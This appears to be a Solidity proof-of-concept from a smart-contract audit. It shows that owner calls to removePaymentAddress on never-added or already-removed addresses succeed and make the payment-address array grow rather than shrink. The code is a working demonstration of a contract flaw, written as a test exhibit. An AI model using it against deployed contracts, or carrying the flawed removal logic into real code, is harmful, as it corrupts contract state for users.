// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address neverAdded = address(0xBEEF);
        uint256 lenBefore = blueprint.getPaymentAddresses().length;

        // Owner attempts to remove an address that was never added.
        (bool okNever, ) = address(blueprint).call(
            abi.encodeWithSelector(Blueprint.removePaymentAddress.selector, neverAdded)
        );
        assertTrue(okNever, "removePaymentAddress on never-added address reverted");

        uint256 lenAfterNever = blueprint.getPaymentAddresses().length;
        assertGt(lenAfterNever, lenBefore, "array did not grow on never-added removal");

        // Add then remove twice; second removal should not inflate the array.
        address token = address(mockToken);
        blueprint.addPaymentAddress(token);
        uint256 lenAfterAdd = blueprint.getPaymentAddresses().length;
        blueprint.removePaymentAddress(token);
        uint256 lenAfterRemove = blueprint.getPaymentAddresses().length;
        assertEq(lenAfterRemove, lenAfterAdd, "array shrank on remove");

        (bool okAgain, ) = address(blueprint).call(
            abi.encodeWithSelector(Blueprint.removePaymentAddress.selector, token)
        );
        assertTrue(okAgain, "second removePaymentAddress reverted");
        uint256 lenAfterAgain = blueprint.getPaymentAddresses().length;
        assertGt(lenAfterAgain, lenAfterRemove, "array did not grow on repeated removal");
    }
}
